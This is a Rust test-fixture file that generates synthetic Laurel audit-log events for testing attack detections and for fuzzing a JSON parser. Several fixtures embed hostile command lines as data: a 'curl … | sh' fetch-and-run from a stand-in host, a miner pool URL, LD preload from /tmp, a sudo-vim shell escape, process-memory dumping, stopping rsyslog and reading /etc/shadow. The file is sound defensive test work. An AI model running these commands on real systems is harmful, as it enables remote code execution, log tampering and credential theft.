//! Test lines shared by the tests of several modules.


pub(crate) const PARENT: &str = r#"{"ID":"100.000:1","SYSCALL":{"arch":"0xc000003e","syscall":59,"success":"yes","exit":0,"items":2,"ppid":1,"pid":500,"auid":1000,"uid":0,"tty":"pts0","ses":3,"comm":"bash","exe":"/usr/bin/bash","key":"tactic_execution","ARGV":["0x1","0x2","0x3","0x4"],"ARCH":"x86_64","SYSCALL":"execve","PID":{"EVENT_ID":"100.000:1"},"PPID":{"START_TIME":"1.0"},"UID":"root","AUID":"u"},"EXECVE":{"argc":3,"ARGV":["bash","-c","echo \"hi\" \\ خ\t"],"ARGV_STR":"x"},"CWD":{"cwd":"/"}}"#;

/// A file created in /tmp (module 36, EventID 11), as Laurel writes it.
pub(crate) const CREATED: &str = r#"{"ID":"100.000:20","SYSCALL":{"arch":"0xc000003e","syscall":257,"success":"yes","exit":3,"items":2,"ppid":500,"pid":501,"auid":1000,"uid":0,"ses":3,"comm":"cp","exe":"/usr/bin/cp","key":"tactic_exec_file_drop","ARGV":["0xffffff9c","0x55","0x241","0x1b6"],"ARCH":"x86_64","SYSCALL":"openat","PID":{"EVENT_ID":"100.000:2"},"PPID":{"EVENT_ID":"100.000:1"},"SPAWNED_BY":{"EVENT_ID":"100.000:1","pid":500,"comm":"bash","exe":"/usr/bin/bash"}},"CWD":{"cwd":"/tmp"},"PATH":[{"item":0,"name":"/tmp/","inode":1,"dev":"00:2a","mode":"0o41777","nametype":"PARENT"},{"item":1,"name":"/tmp/amod-none","inode":77,"dev":"00:2a","mode":"0o100644","nametype":"CREATE"}],"PROCTITLE":{"ARGV":["cp","a","/tmp/amod-none"]}}"#;

/// A connection (module 50, EventID 3), as Laurel writes it.
pub(crate) const CONNECT: &str = r#"{"ID":"100.000:30","SYSCALL":{"arch":"0xc000003e","syscall":42,"success":"no","exit":-115,"items":0,"ppid":500,"pid":501,"auid":1000,"uid":0,"ses":3,"comm":"ls","exe":"/usr/bin/ls","key":"tactic_c2_network_out","ARGV":["0x3","0x7ffd","0x10","0x0"],"ARCH":"x86_64","SYSCALL":"connect","PID":{"EVENT_ID":"100.000:2"},"PPID":{"EVENT_ID":"100.000:1"},"UID":"root","AUID":"u","EXE_HASH":"00","SPAWNED_BY":{"EVENT_ID":"100.000:1","pid":500,"comm":"bash","exe":"/usr/bin/bash","pid":500}},"SOCKADDR":[{"SADDR":{"saddr_fam":"inet","addr":"127.0.0.1","port":8089}}],"PROCTITLE":{"ARGV":["ls","-l"]}}"#;

/// Connections: addresses, calls and keys, the first event of a process, one without an address, more records.
fn connections() -> Vec<String> {
    let to = |a: &str| CONNECT.replace("\"addr\":\"127.0.0.1\"", &format!("\"addr\":\"{}\"", a));
    let mut v: Vec<String> = ["127.0.0.1", "127.8.0.9", "::1", "::ffff:127.0.0.1", "0.0.0.0", "192.0.2.1", "1.1.1.1", "2001:db8::1", "x"].map(to).to_vec();
    for call in ["bind", "sendto", "sendmsg", "socketcall"] {
        v.push(CONNECT.replace("\"SYSCALL\":\"connect\"", &format!("\"SYSCALL\":\"{}\"", call)));
        v.push(CONNECT.replace("\"SYSCALL\":\"connect\"", &format!("\"SYSCALL\":\"{}\"", call)).replace("network_out", "network_bind"));
    }
    v.extend([
        CONNECT.replace("tactic_c2_network_out", "tactic_privesc_runtime_socket"),
        CONNECT.replace("\"key\":\"tactic_c2_network_out\"", "\"key\":null"),
        CONNECT.replace("\"PID\":{\"EVENT_ID\":\"100.000:2\"}", "\"PID\":{\"EVENT_ID\":\"100.000:30\"}"),
        CONNECT.replace("\"PPID\":{\"EVENT_ID\":\"100.000:1\"}", "\"PPID\":{\"START_TIME\":\"1.0\"}"),
        CONNECT.replace("\"SADDR\":{\"saddr_fam\":\"inet\",\"addr\":\"127.0.0.1\",\"port\":8089}", "\"SADDR\":{\"saddr_fam\":\"netlink\"}"),
        CONNECT.replace("\"SOCKADDR\":[", "\"SOCKADDR\":[{\"SADDR\":{\"saddr_fam\":\"inet\",\"addr\":\"192.0.2.1\",\"port\":1}}],\"SOCKADDR\":["),
        CONNECT.replace(",\"PROCTITLE\":", ",\"CWD\":{\"cwd\":\"/\"},\"PROCTITLE\":"),
        CONNECT.replace("\"exe\":\"/usr/bin/ls\"", "\"exe\":\"/usr/bin/\\u006cs\""),
        CONNECT.replace("\"PROCTITLE\":{\"ARGV\":[\"ls\",\"-l\"]}", "\"PROCTITLE\":{\"ARGV\":[\"ls\",\"-l\"]"),
    ]);
    v
}

/// The fields of EXECVE for this list of arguments (and what is behind it).
fn with_argc(argv: &str) -> String {
    let o: serde_json::Value = serde_json::from_str(&format!("{{\"ARGV\":{}}}", argv)).unwrap();
    format!("\"argc\":{},\"ARGV\":{}", o["ARGV"].as_array().unwrap().len(), argv)
}

/// Events that the detections over program starts and files look for (detect/exec.rs, files.rs), each of them once.
fn detected() -> Vec<String> {
    // a program start: process, parent, programs, arguments, more fields of SYSCALL
    let mut n = 0;
    let mut start = |pid: u32, ppid: u32, exe: &str, parent: &str, argv: &str, more: &str| {
        n += 1;
        PARENT.replace("100.000:1\"", &format!("200.{:03}:{}\"", n, n)).replace("\"pid\":500,", &format!("\"pid\":{},", pid))
            .replace("\"ppid\":1,", &format!("\"ppid\":{},", ppid)).replace("/usr/bin/bash", exe)
            .replace("\"argc\":3,\"ARGV\":[\"bash\",\"-c\",\"echo \\\"hi\\\" \\\\ خ\\t\"]", &with_argc(argv))
            .replace("\"UID\":\"root\"", &format!("\"SPAWNED_BY\":{{\"EVENT_ID\":\"200.000:0\",\"pid\":{},\"comm\":\"x\",\"exe\":\"{}\",\"pid\":{}}},{}\"UID\":\"root\"",
                                                 ppid, parent, ppid, more))
    };
    let (bash, sudo) = ("/usr/bin/bash", "/usr/bin/sudo");
    let mut v = vec![
        start(601, 600, "/tmp/x", bash, r#"["x","-o","stratum%2btcp://192.0.2.1:3333"]"#, ""),
        start(602, 600, "/usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2", bash, r#"["ld.so","--preload","/tmp/x.so","/usr/bin/true"]"#, ""),
        start(603, 610, "/usr/bin/dash", "/usr/bin/java", r#"["sh","-c","id"]"#, "\"LABELS\":[\"app_server\"],").replace("\"auid\":1000", "\"auid\":4294967295"),
        start(604, 600, "/usr/sbin/lvm", bash, r#"["lvremove","-f","vg/s"]"#, ""),
        start(605, 600, bash, bash, r#"["bash","-c","curl -s http://192.0.2.1/a | sh"]"#, ""),
        start(607, 606, "/usr/bin/curl", bash, r#"["curl","http://192.0.2.1/a"]"#, ""),
        start(608, 606, bash, bash, r#"["bash"]"#, ""),
        CREATED.replace("/usr/bin/cp", "/usr/bin/curl").replace("100.000:20", "200.008:20"),
        start(609, 600, "/tmp/amod-none", bash, r#"["./amod-none"]"#, ""),
        start(610, 600, "/usr/bin/systemctl", bash, r#"["systemctl","stop","rsyslog"]"#, ""),
        start(611, 600, "/usr/bin/ssh", bash, r#"["ssh","-l","u","192.0.2.1"]"#, ""),
        start(612, 600, "/usr/bin/ssh-add", bash, r#"["ssh-add","-l"],"ENV":{"SSH_AUTH_SOCK":"/run/user/1001/ssh"}"#, ""),
        start(613, 600, "/usr/bin/dd", bash, r#"["dd","if=/proc/812/mem","of=x"]"#, ""),
        start(614, 600, sudo, bash, r#"["sudo","vim","f"]"#, ""),
        start(615, 614, "/usr/bin/vim.basic", sudo, r#"["vim","f"]"#, ""),
        start(616, 615, bash, "/usr/bin/vim.basic", r#"["/bin/bash"]"#, ""),
        start(617, 600, "/tmp/id", bash, r#"["id"]"#, ""),
        // a script of a package, with other code beside it
        start(618, 600, "/usr/bin/python3.14", bash, r#"["python3","/usr/bin/lsb_release","-a"],"ENV":{"HISTSIZE":"0","PYTHONPATH":"/tmp/x%20y"}"#, ""),
        start(619, 600, "/usr/bin/python3.14", bash, r#"["python3","/usr/bin/lsb_release","-a"]"#, "")
            .replace("\"CWD\":{", "\"PATH\":[{\"item\":0,\"name\":\"/tmp/v/bin/python3\",\"nametype\":\"NORMAL\"},{\"item\":1,\"name\":\"/lib64/ld.so\"}],\"CWD\":{"),
        // a rename to a hidden name, and one that failed
        CREATED.replace("\"SYSCALL\":\"openat\"", "\"SYSCALL\":\"rename\"").replace("/tmp/amod-none", "/tmp/.amod-none"),
        CREATED.replace("\"SYSCALL\":\"openat\"", "\"SYSCALL\":\"rename\"").replace("/tmp/amod-none", "/tmp/.amod-none").replace("\"success\":\"yes\"", "\"success\":\"no\""),
    ];
    for c in ["whoami", "uname", "hostname", "ps", "ss", "lsmod", "mount", "last", "lscpu"] {
        v.push(start(620, 600, &format!("/usr/bin/{}", c), bash, &format!("[\"{}\"]", c), ""));
    }
    // a program makes a connection to this host, then the file that it wrote is run
    v.extend([
        start(630, 600, "/tmp/getit", bash, r#"["getit"]"#, ""),
        CONNECT.replace("\"pid\":501", "\"pid\":630").replace("/usr/bin/ls", "/tmp/getit").replace("100.000:30", "200.030:30"),
        CREATED.replace("\"pid\":501", "\"pid\":630").replace("/usr/bin/cp", "/tmp/getit").replace("/tmp/amod-none", "/tmp/amod-got").replace("100.000:20", "200.031:31"),
        start(631, 600, "/tmp/amod-got", bash, r#"["./amod-got"]"#, ""),
    ]);
    v
}

/// Lines built from PARENT by text substitution: children of it, unusual values, broken lines.
pub(crate) fn corpus() -> Vec<Vec<u8>> {
    let child = PARENT.replace("100.000:1\",\"SYSCALL", "100.000:2\",\"SYSCALL")
        .replace("\"PID\":{\"EVENT_ID\":\"100.000:1\"},\"PPID\":{\"START_TIME\":\"1.0\"}",
                 "\"PID\":{\"EVENT_ID\":\"100.000:2\"},\"PPID\":{\"EVENT_ID\":\"100.000:1\"}")
        .replace("\"argc\":3,\"ARGV\":[\"bash\",\"-c\",\"echo \\\"hi\\\" \\\\ خ\\t\"]", &with_argc("[\"ls\",\"-l\"]"));
    let open = r#"{"ID":"100.000:3","SYSCALL":{"arch":"0xc000003e","syscall":257,"success":"yes","exit":3,"items":1,"ppid":500,"pid":501,"auid":1000,"uid":0,"comm":"ls","exe":"/usr/bin/ls","key":null,"ARGV":["0xffffff9c","0x55","0x0","0x0"],"ARCH":"x86_64","SYSCALL":"openat","PID":{"EVENT_ID":"100.000:2"},"PPID":{"EVENT_ID":"100.000:1"},"SPAWNED_BY":{"EVENT_ID":"100.000:1","pid":500,"comm":"bash"}},"PATH":[{"name":"/etc/shadow"}]}"#;
    let mut v: Vec<String> = vec![
        PARENT.into(), child.clone(), open.into(),
        open.replace("\"0x0\",\"0x0\"]", "\"0x241\",\"0x1b6\"]"), // O_WRONLY|O_CREAT|O_TRUNC
        open.replace("\"key\":null", "\"key\":\"tactic_cred_access\""),
        open.replace("\"key\":null", "\"key\":\"a\\\"b\""),
        open.replace("\"SYSCALL\":\"openat\"", "\"SYSCALL\":\"connect\""),
        open.replace("\"SYSCALL\":\"openat\"", "\"SYSCALL\":\"no_such_call\""),
        open.replace("\"PPID\":{\"EVENT_ID\":\"100.000:1\"}", "\"PPID\":{\"EVENT_ID\":\"999.000:9\"}"),
        open.replace("\"PPID\":{\"EVENT_ID\":\"100.000:1\"}", "\"PPID\":5"),
        open.replace("\"PPID\":{\"EVENT_ID\":\"100.000:1\"}", "\"PPID\":{\"EVENT_ID\":\"100.000:1\",\"x\":1}"),
        open.replace("\"SPAWNED_BY\":{\"EVENT_ID\":\"100.000:1\"", "\"SPAWNED_BY\":{\"EVENT_ID\":\"100.000:2\""),
        open.replace(",\"SPAWNED_BY\":{\"EVENT_ID\":\"100.000:1\",\"pid\":500,\"comm\":\"bash\"}", ""),
        open.replace("\"comm\":\"ls\"", "\"comm\":\"l\\\"s\\u00e9\""),
        // a key twice (Laurel does this): the last one counts
        open.replace("\"PATH\":", "\"PATH\":[],\"PATH\":"),
        // records in another order, SYSCALL not first
        r#"{"ID":"100.000:4","CWD":{"cwd":"/"},"SYSCALL":{"syscall":"x","key":null,"ARGV":[],"ARCH":"x","SYSCALL":"openat","PPID":{"EVENT_ID":"100.000:1"}}}"#.into(),
        r#"{"ID":"100.000:5","SERVICE_START":{"pid":1,"msg":{"unit":"x"}}}"#.into(),
        r#"{"ID":"100.000:6","SYSCALL":"not an object"}"#.into(),
        r#"{"ID":"100.000:7","SYSCALL":{}}"#.into(),
        r#"{"ID":"100.000:8","SYSCALL":{"key":null,"ARGV":[],"ARCH":"x","SYSCALL":"execve"},"EXECVE":{"ARGV":[1,null,"a"]}}"#.into(),
        r#"{"ID":"100.000:9","SYSCALL":{"key":null,"ARGV":[],"ARCH":"x","SYSCALL":"execve"},"EXECVE":{"ARGV":"str"}}"#.into(),
        r#"{"ID":"100.000:10","SYSCALL":{"key":null,"ARGV":[],"ARCH":"x","SYSCALL":"execve"},"PROCTITLE":{"ARGV":["p","q"]}}"#.into(),
        r#"{"ID":"100.000:11","EVENT":{"EventID":1},"SYSCALL":{"key":null}}"#.into(),
        r#"{"ID":5,"SYSCALL":{}}"#.into(),
        r#"{"ID":"","SYSCALL":{"key":null,"ARGV":[],"ARCH":"x","SYSCALL":"execve"},"EXECVE":{"ARGV":["e"]}}"#.into(),
        r#"{"ID":"100.000:12","SYSCALL":{"key":null,"ARGV":[],"ARCH":"x","SYSCALL":"openat","PPID":{"EVENT_ID":"100.000:2"}},"BPRM_FCAPS":{}}"#.into(),
        "".into(), "   ".into(), "[1,2]".into(), "\"s\"".into(), "null".into(), "{".into(), "{\"ID\":\"1\"".into(),
        "not json".into(), "{\"ID\":\"1.0:1\"} trailing".into(),
        "{\"ID\":\"100.000:13\",\"SYSCALL\":{\"key\":null,\"ARGV\":[\"0x0\",".into(),
        // found by review (2026-12-15): text after the object, a cut line followed by the next one, ID twice,
        // an EVENT already there, ID not first, a space before it
        format!("{}GARBAGE", open),
        format!("{}{}", &open[..120], open),
        open.replace("\"PATH\":[{", "\"ID\":\"999.000:7\",\"PATH\":[{"),
        open.replace("\"PATH\":[{", "\"EVENT\":{\"EventID\":5},\"PATH\":[{"),
        open.replace("{\"ID\":\"100.000:3\",", "{").replace("]}", "],\"ID\":\"100.000:3\"}"),
        open.replacen("{", "{ ", 1),
        format!(" {}", open),
        // created files (module 36): a file, a hidden name (DET-117), a directory, read only, a file relative to CWD
        CREATED.into(),
        // ... by a program that another one became, whose name has a quote, braces and a backslash
        CREATED.replace(r#""SPAWNED_BY":{"EVENT_ID":"100.000:1","pid":500,"comm":"bash","exe":"/usr/bin/bash"}"#,
                        r#""SPAWNED_BY":{"EVENT_ID":"100.000:2","pid":501,"comm":"a\"}\\{b","exe":"/tmp/a\"}\\{b"}"#),
        CREATED.replace("/tmp/amod-none", "/tmp/.amod-none"),
        CREATED.replace("\"SYSCALL\":\"openat\"", "\"SYSCALL\":\"mkdir\"").replace("0o100644", "0o40700"),
        CREATED.replace("0x241", "0x0"),
        CREATED.replace("\"name\":\"/tmp/amod-none\"", "\"name\":\".x/%ff\""),
        // the same with another record, a field twice, spaces, and a key of discovery
        CREATED.replace(",\"CWD\":", ",\"KERN_MODULE\":{\"name\":\"x\"},\"CWD\":"),
        CREATED.replace("\"ARCH\":", "\"key\":\"tactic_cred_access\",\"ARCH\":"),
        CREATED.replace("\"PID\":", "\"key\":\"tactic_cred_access\",\"PID\":"),
        CREATED.replace("\"PID\":", "\"SYSCALL\":\"execve\",\"PID\":"),
        CREATED.replace("\"PID\":", "\"ARGV\":[\"0x0\",\"0x0\",\"0x0\"],\"PID\":"),
        CREATED.replace("\"CWD\":{", "\"CWD\": {"),
        CREATED.replace("tactic_exec_file_drop", "tactic_discovery_policy"),
        // in a container, in a service, in both, in a container with an odd name (LXC); a program that starts there, a created file
        open.replace("\"PID\":{\"EVENT_ID\":\"100.000:2\"}", "\"PID\":{\"EVENT_ID\":\"100.000:2\",\"container\":{\"id\":\"0123456789abcdef\"}}"),
        open.replace("\"PID\":{\"EVENT_ID\":\"100.000:2\"}", "\"PID\":{\"EVENT_ID\":\"100.000:2\",\"systemd_service\":[\"user@1000\",\"a\\\\x2d]}b\"]}"),
        open.replace("\"PID\":{\"EVENT_ID\":\"100.000:2\"}", "\"PID\":{\"EVENT_ID\":\"100.000:2\",\"container\":{\"id\":\"0123456789abcdef\"},\"systemd_service\":[\"x\"]}"),
        open.replace("\"PID\":{\"EVENT_ID\":\"100.000:2\"}", "\"PID\":{\"EVENT_ID\":\"100.000:2\",\"container\":{\"id\":\"a%2f/..\"}}"),
        open.replace("\"PID\":{\"EVENT_ID\":\"100.000:2\"}", "\"PID\":{\"EVENT_ID\":\"100.000:2\",\"container\":{\"id\":\"\"},\"systemd_service\":[]}"),
        child.replace("\"PID\":{\"EVENT_ID\":\"100.000:2\"}", "\"PID\":{\"EVENT_ID\":\"100.000:2\",\"container\":{\"id\":\"0123456789abcdef\"}}"),
        CREATED.replace("\"PID\":{\"EVENT_ID\":\"100.000:2\"}", "\"PID\":{\"EVENT_ID\":\"100.000:2\",\"container\":{\"id\":\"0123456789abcdef\"}}"),
        CONNECT.replace("\"PID\":{\"EVENT_ID\":\"100.000:2\"}", "\"PID\":{\"EVENT_ID\":\"100.000:2\",\"container\":{\"id\":\"0123456789abcdef\"}}"),
        // DET-091: a web user, a labelled process, a labelled server's own start, and a web user's open (not EventID 1)
        child.replace("\"UID\":\"root\"", "\"UID\":\"www-data\""),
        child.replace("\"AUID\":\"u\"", "\"AUID\":\"www-data\""),
        child.replace("\"UID\":\"root\"", "\"UID\":\"root\",\"LABELS\":[\"remote_ssh\",\"web_server\"]"),
        child.replace("\"UID\":\"root\"", "\"UID\":\"root\",\"LABELS\":[\"web_server\"]").replace("/usr/bin/bash", "/usr/sbin/nginx"),
        child.replace("\"key\":\"tactic_execution\"", "\"key\":\"tactic_execution_tmp\"").replace("\"UID\":\"root\"", "\"UID\":\"nginx\""),
        open.replace("\"uid\":0", "\"uid\":33,\"UID\":\"www-data\""),
    ];
    // the same lines once more: the second time every reference is in the cache
    let again = v.clone();
    v.extend(detected());
    v.extend(connections());
    v.extend(again);
    let mut out: Vec<Vec<u8>> = v.into_iter().map(String::into_bytes).collect();
    out.push(b"{\"ID\":\"1.0:1\",\"S\":\"\xff\xfe\"}".to_vec()); // invalid UTF-8
    out.push(b"\xff".to_vec());
    out.push(vec![b'['; 10_000]); // deep nesting: serde_json's limit, no stack overflow
    out
}

/// `n` lines, each one of `seeds` with 1 to 3 random changes: a byte less, one more, another one, or the end cut off.
pub(crate) fn mutations(seeds: &[Vec<u8>], n: usize) -> impl Iterator<Item = Vec<u8>> + '_ {
    let mut x: u64 = 0x2545F4914F6CDD1D;
    let mut rnd = move |n: usize| {
        x ^= x << 13;
        x ^= x >> 7;
        x ^= x << 17;
        (x % n as u64) as usize
    };
    (0..n).map(move |_| {
        let mut l = seeds[rnd(seeds.len())].clone();
        for _ in 0..1 + rnd(3) {
            if l.is_empty() {
                break;
            }
            let at = rnd(l.len());
            match rnd(4) {
                0 => { l.remove(at); }
                1 => l.insert(at, b",:{}[]\"\\ 0aeE-+.\n"[rnd(17)]),
                2 => l[at] = rnd(256) as u8,
                _ => l.truncate(at),
            }
        }
        l
    })
}
